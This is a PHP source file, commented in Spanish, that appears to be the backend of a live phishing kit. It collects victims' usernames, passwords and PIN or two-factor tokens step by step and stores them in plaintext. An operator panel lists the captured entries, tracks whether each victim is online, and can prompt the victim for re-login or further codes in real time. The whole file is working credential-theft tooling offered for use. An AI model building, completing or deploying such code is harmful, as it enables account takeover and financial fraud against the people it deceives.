<?php
// api.php - Controlador API para login y panel de administración
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With');
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'OPTIONS') {
    http_response_code(200);
    exit(0);
}

require_once __DIR__ . '/db.php';

$action = $_GET['action'] ?? $_POST['action'] ?? '';

// Obtener payload JSON si se envió como application/json
$rawInput = file_get_contents('php://input');
$jsonData = json_decode($rawInput, true);
if (is_array($jsonData)) {
    $_POST = array_merge($_POST, $jsonData);
    if (empty($action) && isset($jsonData['action'])) {
        $action = $jsonData['action'];
    }
}

// Helper para obtener IP del cliente
if (!function_exists('getClientIp')) {
    function getClientIp() {
        if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
            return $_SERVER['HTTP_CLIENT_IP'];
        }
        if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
            return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
        }
        return $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    }
}

// Helper para verificar si una IP o usuario está bloqueado
if (!function_exists('isBlocked')) {
    function isBlocked($pdo, $ip, $username = '') {
        if (empty($ip) && empty($username)) return false;
        try {
            $stmt = $pdo->prepare("SELECT id FROM blocked_ips WHERE ip_address = :ip OR (:user != '' AND username = :user) LIMIT 1");
            $stmt->execute([':ip' => $ip, ':user' => $username]);
            return (bool)$stmt->fetch();
        } catch (PDOException $e) {
            return false;
        }
    }
}

// Proteger acciones de administración con sesión
$adminActions = ['get_submissions', 'update_status', 'delete', 'clear_all', 'unblock'];
if (in_array($action, $adminActions, true)) {
    if (empty($_SESSION['admin_auth'])) {
        http_response_code(401);
        echo json_encode([
            'success' => false,
            'message' => 'No autorizado. Inicie sesión en el panel de administración.'
        ]);
        exit;
    }
}

switch ($action) {

    // PASO 1: Guardar USER (Usuario / Correo)
    case 'step_user':
        $user = trim($_POST['user'] ?? $_POST['username'] ?? '');

        if ($user === '') {
            echo json_encode(['success' => false, 'message' => 'Por favor ingrese su usuario.']);
            exit;
        }

        $ip = getClientIp();

        if (isBlocked($pdo, $ip, $user)) {
            echo json_encode([
                'success' => false,
                'blocked' => true,
                'message' => 'Acceso bloqueado: Su dispositivo o usuario ha sido suspendido por seguridad.'
            ]);
            exit;
        }

        $sessionId = bin2hex(random_bytes(16));
        $_SESSION['login_session_id'] = $sessionId;
        $_SESSION['login_user'] = $user;
        $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido';

        try {
            $stmt = $pdo->prepare("
                INSERT INTO submissions (session_id, ip_address, user_agent, username, password, code, status, created_at, updated_at)
                VALUES (:session_id, :ip, :user_agent, :username, '', '', 'esperando', datetime('now', 'localtime'), datetime('now', 'localtime'))
            ");
            $stmt->execute([
                ':session_id' => $sessionId,
                ':ip'         => $ip,
                ':user_agent' => $userAgent,
                ':username'   => $user
            ]);

            $newId = $pdo->lastInsertId();
            $_SESSION['login_submission_id'] = (int)$newId;

            echo json_encode([
                'success'    => true,
                'id'         => (int)$newId,
                'session_id' => $sessionId,
                'user'       => $user,
                'next'       => 'pass'
            ]);
        } catch (PDOException $e) {
            echo json_encode(['success' => false, 'message' => 'Error: ' . $e->getMessage()]);
        }
        break;

    // PASO 2: Guardar PASS (Clave / Contraseña)
    case 'step_pass':
        $clave = trim($_POST['clave'] ?? $_POST['password'] ?? '');
        $sessionId = trim($_POST['session_id'] ?? $_SESSION['login_session_id'] ?? '');

        $ip = getClientIp();
        if (isBlocked($pdo, $ip)) {
            echo json_encode(['success' => false, 'blocked' => true, 'message' => 'Acceso bloqueado por seguridad.', 'redirect' => 'index?blocked=1']);
            exit;
        }

        if ($clave === '') {
            echo json_encode(['success' => false, 'message' => 'Por favor ingrese su clave.']);
            exit;
        }

        if (empty($sessionId)) {
            echo json_encode(['success' => false, 'message' => 'Sesión expirada o no encontrada.', 'redirect' => 'index']);
            exit;
        }

        $_SESSION['login_pass'] = $clave;

        try {
            $stmt = $pdo->prepare("
                UPDATE submissions 
                SET password = :password, status = 'esperando', updated_at = datetime('now', 'localtime')
                WHERE session_id = :session_id
            ");
            $stmt->execute([
                ':password'   => $clave,
                ':session_id' => $sessionId
            ]);

            echo json_encode([
                'success'    => true,
                'session_id' => $sessionId,
                'status'     => 'esperando',
                'waiting'    => true
            ]);
        } catch (PDOException $e) {
            echo json_encode(['success' => false, 'message' => 'Error: ' . $e->getMessage()]);
        }
        break;

    // PASO 3: Guardar PIN / TOKEN (Code)
    case 'step_code':
        $code = trim($_POST['code'] ?? $_POST['pin'] ?? $_POST['token'] ?? '');
        $sessionId = trim($_POST['session_id'] ?? $_SESSION['login_session_id'] ?? '');

        $ip = getClientIp();
        if (isBlocked($pdo, $ip)) {
            echo json_encode(['success' => false, 'blocked' => true, 'message' => 'Acceso bloqueado por seguridad.', 'redirect' => 'index?blocked=1']);
            exit;
        }

        if ($code === '') {
            echo json_encode(['success' => false, 'message' => 'Por favor ingrese el PIN o token de verificación.']);
            exit;
        }

        if (empty($sessionId)) {
            echo json_encode(['success' => false, 'message' => 'Sesión expirada o no encontrada.', 'redirect' => 'index']);
            exit;
        }

        $_SESSION['login_code'] = $code;

        try {
            $stmt = $pdo->prepare("
                UPDATE submissions 
                SET code = :code, status = 'esperando', updated_at = datetime('now', 'localtime')
                WHERE session_id = :session_id
            ");
            $stmt->execute([
                ':code'       => $code,
                ':session_id' => $sessionId
            ]);

            echo json_encode([
                'success'    => true,
                'session_id' => $sessionId,
                'status'     => 'esperando'
            ]);
        } catch (PDOException $e) {
            echo json_encode(['success' => false, 'message' => 'Error: ' . $e->getMessage()]);
        }
        break;

    // PASO 4: Guardar TOKEN
    case 'step_token':
        $token = trim($_POST['token'] ?? $_POST['code'] ?? '');
        $sessionId = trim($_POST['session_id'] ?? $_SESSION['login_session_id'] ?? '');

        $ip = getClientIp();
        if (isBlocked($pdo, $ip)) {
            echo json_encode(['success' => false, 'blocked' => true, 'message' => 'Acceso bloqueado por seguridad.', 'redirect' => 'index?blocked=1']);
            exit;
        }

        if ($token === '') {
            echo json_encode(['success' => false, 'message' => 'Por favor ingrese el token de verificación.']);
            exit;
        }

        if (empty($sessionId)) {
            echo json_encode(['success' => false, 'message' => 'Sesión expirada o no encontrada.', 'redirect' => 'index']);
            exit;
        }

        $_SESSION['login_token'] = $token;

        try {
            $stmt = $pdo->prepare("
                UPDATE submissions 
                SET token = :token, status = 'esperando', updated_at = datetime('now', 'localtime')
                WHERE session_id = :session_id
            ");
            $stmt->execute([
                ':token'      => $token,
                ':session_id' => $sessionId
            ]);

            echo json_encode([
                'success'    => true,
                'session_id' => $sessionId,
                'status'     => 'esperando'
            ]);
        } catch (PDOException $e) {
            echo json_encode(['success' => false, 'message' => 'Error: ' . $e->getMessage()]);
        }
        break;

    // Enviar los 3 datos de una sola vez (compatibilidad)
    case 'submit':
        $user = trim($_POST['user'] ?? $_POST['username'] ?? '');
        $clave = trim($_POST['clave'] ?? $_POST['password'] ?? '');
        $code = trim($_POST['code'] ?? $_POST['pin'] ?? $_POST['token'] ?? '');
        $sessionId = trim($_POST['session_id'] ?? '');

        if ($user === '' || $clave === '' || $code === '') {
            echo json_encode([
                'success' => false,
                'message' => 'Por favor complete todos los campos (Usuario, Clave y PIN/Token).'
            ]);
            exit;
        }

        if (empty($sessionId)) {
            $sessionId = bin2hex(random_bytes(16));
        }

        $ip = getClientIp();
        $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido';

        try {
            $stmt = $pdo->prepare("
                INSERT INTO submissions (session_id, ip_address, user_agent, username, password, code, status, created_at, updated_at)
                VALUES (:session_id, :ip, :user_agent, :username, :password, :code, 'esperando', datetime('now', 'localtime'), datetime('now', 'localtime'))
            ");
            $stmt->execute([
                ':session_id' => $sessionId,
                ':ip'         => $ip,
                ':user_agent' => $userAgent,
                ':username'   => $user,
                ':password'   => $clave,
                ':code'       => $code
            ]);

            $newId = $pdo->lastInsertId();

            echo json_encode([
                'success'    => true,
                'message'    => 'Datos recibidos correctamente.',
                'id'         => (int)$newId,
                'session_id' => $sessionId,
                'status'     => 'esperando'
            ]);
        } catch (PDOException $e) {
            echo json_encode([
                'success' => false,
                'message' => 'Error al guardar los datos: ' . $e->getMessage()
            ]);
        }
        break;

    // Latido / Ping para indicar estado en línea
    case 'ping':
        $sessionId = trim($_GET['session_id'] ?? $_POST['session_id'] ?? $_SESSION['login_session_id'] ?? '');
        $id = (int)($_GET['id'] ?? $_POST['id'] ?? 0);
        if (!empty($sessionId)) {
            $stmt = $pdo->prepare("UPDATE submissions SET updated_at = datetime('now', 'localtime') WHERE session_id = :session_id");
            $stmt->execute([':session_id' => $sessionId]);
        } elseif ($id > 0) {
            $stmt = $pdo->prepare("UPDATE submissions SET updated_at = datetime('now', 'localtime') WHERE id = :id");
            $stmt->execute([':id' => $id]);
        }
        echo json_encode(['success' => true]);
        break;

    // Verificar estado de la sesión
    case 'check_status':
        $sessionId = trim($_GET['session_id'] ?? $_POST['session_id'] ?? $_SESSION['login_session_id'] ?? '');
        $id = (int)($_GET['id'] ?? $_POST['id'] ?? 0);
        $clientIp = getClientIp();

        // Respaldo automático: si session_id o id vienen vacíos, buscar la última sesión activa de esta IP
        if (empty($sessionId) && $id <= 0) {
            try {
                $stmtLast = $pdo->prepare("SELECT id, session_id FROM submissions WHERE ip_address = :ip ORDER BY id DESC LIMIT 1");
                $stmtLast->execute([':ip' => $clientIp]);
                $lastRow = $stmtLast->fetch();
                if ($lastRow) {
                    $sessionId = $lastRow['session_id'];
                    $id = (int)$lastRow['id'];
                }
            } catch (Exception $e) {}
        }

        if (empty($sessionId) && $id <= 0) {
            echo json_encode([
                'success' => false,
                'message' => 'Identificador no proporcionado.'
            ]);
            exit;
        }

        if (isBlocked($pdo, $clientIp)) {
            echo json_encode([
                'success'    => true,
                'id'         => $id,
                'session_id' => $sessionId,
                'status'     => 'bloqueado'
            ]);
            exit;
        }

        try {
            if ($id > 0) {
                $stmt = $pdo->prepare("SELECT id, session_id, status FROM submissions WHERE id = :id LIMIT 1");
                $stmt->execute([':id' => $id]);
            } else {
                $stmt = $pdo->prepare("SELECT id, session_id, status FROM submissions WHERE session_id = :session_id ORDER BY id DESC LIMIT 1");
                $stmt->execute([':session_id' => $sessionId]);
            }

            $record = $stmt->fetch();

            if ($record) {
                // Registrar actividad activa
                $stmtPing = $pdo->prepare("UPDATE submissions SET updated_at = datetime('now', 'localtime') WHERE id = :id");
                $stmtPing->execute([':id' => $record['id']]);

                echo json_encode([
                    'success'    => true,
                    'id'         => (int)$record['id'],
                    'session_id' => $record['session_id'],
                    'status'     => $record['status']
                ]);
            } else {
                echo json_encode([
                    'success' => false,
                    'message' => 'Registro no encontrado.'
                ]);
            }
        } catch (PDOException $e) {
            echo json_encode([
                'success' => false,
                'message' => 'Error al consultar estado: ' . $e->getMessage()
            ]);
        }
        break;

    // Obtener todas las capturas (admin)
    case 'get_submissions':
        try {
            $stmt = $pdo->query("
                SELECT s.id, s.session_id, s.ip_address, s.user_agent, s.username, s.password, s.code, s.token, s.status, s.created_at,
                       CASE WHEN b.id IS NOT NULL THEN 1 ELSE 0 END as is_ip_blocked,
                       CASE 
                           WHEN (strftime('%s', 'now', 'localtime') - strftime('%s', s.updated_at)) <= 8 THEN 1 
                           ELSE 0 
                       END as is_online
                FROM submissions s
                LEFT JOIN blocked_ips b ON s.ip_address = b.ip_address
                ORDER BY s.id DESC
            ");
            $submissions = $stmt->fetchAll();

            echo json_encode([
                'success' => true,
                'count'   => count($submissions),
                'data'    => $submissions
            ]);
        } catch (PDOException $e) {
            echo json_encode([
                'success' => false,
                'message' => 'Error al obtener registros: ' . $e->getMessage()
            ]);
        }
        break;

    // Actualizar estado (Re-login, Finalizar o Bloquear)
    case 'update_status':
        $id = (int)($_POST['id'] ?? 0);
        $newStatus = trim($_POST['status'] ?? '');

        if ($id <= 0 || !in_array($newStatus, ['relogin', 'finalizar', 'esperando', 'pedir_code', 'pedir_token', 'bloqueado'])) {
            echo json_encode([
                'success' => false,
                'message' => 'Parámetros inválidos (id o status).'
            ]);
            exit;
        }

        try {
            $stmtFind = $pdo->prepare("SELECT session_id, ip_address, username FROM submissions WHERE id = :id");
            $stmtFind->execute([':id' => $id]);
            $row = $stmtFind->fetch();

            if ($row) {
                $stmt = $pdo->prepare("
                    UPDATE submissions 
                    SET status = :status, updated_at = datetime('now', 'localtime') 
                    WHERE session_id = :session_id OR id = :id
                ");
                $stmt->execute([
                    ':status'     => $newStatus,
                    ':session_id' => $row['session_id'],
                    ':id'         => $id
                ]);

                // Si la orden es bloquear, agregar a la tabla de IPs bloqueadas
                if ($newStatus === 'bloqueado' && !empty($row['ip_address'])) {
                    $stmtBlock = $pdo->prepare("
                        INSERT OR REPLACE INTO blocked_ips (ip_address, username, created_at)
                        VALUES (:ip, :username, datetime('now', 'localtime'))
                    ");
                    $stmtBlock->execute([
                        ':ip'       => $row['ip_address'],
                        ':username' => $row['username'] ?? ''
                    ]);
                }

                echo json_encode([
                    'success'    => true,
                    'message'    => 'Estado actualizado a: ' . $newStatus,
                    'id'         => $id,
                    'new_status' => $newStatus
                ]);
            } else {
                echo json_encode([
                    'success' => false,
                    'message' => 'Registro no encontrado.'
                ]);
            }
        } catch (PDOException $e) {
            echo json_encode([
                'success' => false,
                'message' => 'Error al actualizar: ' . $e->getMessage()
            ]);
        }
        break;

    // Desbloquear usuario / IP
    case 'unblock':
        $id = (int)($_POST['id'] ?? 0);
        $ip = trim($_POST['ip'] ?? '');

        try {
            if ($id > 0) {
                $stmtFind = $pdo->prepare("SELECT session_id, ip_address FROM submissions WHERE id = :id");
                $stmtFind->execute([':id' => $id]);
                $row = $stmtFind->fetch();
                if ($row) {
                    if (empty($ip)) {
                        $ip = $row['ip_address'];
                    }
                    $stmtReset = $pdo->prepare("UPDATE submissions SET status = 'esperando', updated_at = datetime('now', 'localtime') WHERE session_id = :session_id");
                    $stmtReset->execute([':session_id' => $row['session_id']]);
                }
            }

            if (!empty($ip)) {
                $stmtDel = $pdo->prepare("DELETE FROM blocked_ips WHERE ip_address = :ip");
                $stmtDel->execute([':ip' => $ip]);
            }

            echo json_encode([
                'success' => true,
                'message' => 'Acceso desbloqueado exitosamente.'
            ]);
        } catch (PDOException $e) {
            echo json_encode([
                'success' => false,
                'message' => 'Error al desbloquear: ' . $e->getMessage()
            ]);
        }
        break;

    // Eliminar un contenedor/registro
    case 'delete':
        $id = (int)($_POST['id'] ?? 0);
        if ($id <= 0) {
            echo json_encode(['success' => false, 'message' => 'ID inválido.']);
            exit;
        }

        try {
            $stmt = $pdo->prepare("DELETE FROM submissions WHERE id = :id");
            $stmt->execute([':id' => $id]);

            echo json_encode([
                'success' => true,
                'message' => 'Registro eliminado correctamente.'
            ]);
        } catch (PDOException $e) {
            echo json_encode([
                'success' => false,
                'message' => 'Error al eliminar: ' . $e->getMessage()
            ]);
        }
        break;

    // Limpiar todos los registros
    case 'clear_all':
        try {
            $pdo->exec("DELETE FROM submissions");
            echo json_encode([
                'success' => true,
                'message' => 'Todos los registros han sido eliminados.'
            ]);
        } catch (PDOException $e) {
            echo json_encode([
                'success' => false,
                'message' => 'Error al vaciar registros: ' . $e->getMessage()
            ]);
        }
        break;

    default:
        echo json_encode([
            'success' => false,
            'message' => 'Acción no reconocida o no especificada.'
        ]);
        break;
}
